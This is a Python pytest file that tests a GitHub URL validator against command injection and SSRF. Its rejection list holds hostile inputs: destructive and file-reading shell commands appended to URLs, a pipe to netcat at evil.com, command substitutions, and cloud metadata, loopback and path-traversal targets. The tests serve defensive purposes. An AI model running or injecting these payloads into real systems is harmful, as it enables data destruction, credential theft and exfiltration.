"""Security tests for GitHub URL ingestion sanitizer (command injection & SSRF)."""

from __future__ import annotations

import pytest
from app.ingestion.validator import ValidationError, validate_github_url


@pytest.mark.parametrize(
    "valid_url",
    [
        "https://github.com/octocat/Hello-World",
        "https://github.com/google/adk-python.git",
        "https://github.com/org_1/repo.name-2",
    ],
)
def test_accepts_valid_github_urls(valid_url: str) -> None:
    assert validate_github_url(valid_url) == valid_url


@pytest.mark.parametrize(
    "malicious_url",
    [
        "https://github.com/org/repo; rm -rf /",
        "https://github.com/org/repo && cat /etc/passwd",
        "https://github.com/org/repo | nc evil.com 4444",
        "https://github.com/org/$(whoami)",
        "https://github.com/org/`id`",
        "file:///etc/passwd",
        "http://169.254.169.254/latest/meta-data/",
        "https://127.0.0.1/org/repo",
        "https://evil.com/org/repo",
        "https://user:pass@github.com/org/repo",
        "https://github.com/org/repo/../../secret",
    ],
)
def test_rejects_malicious_urls(malicious_url: str) -> None:
    with pytest.raises(ValidationError):
        validate_github_url(malicious_url)
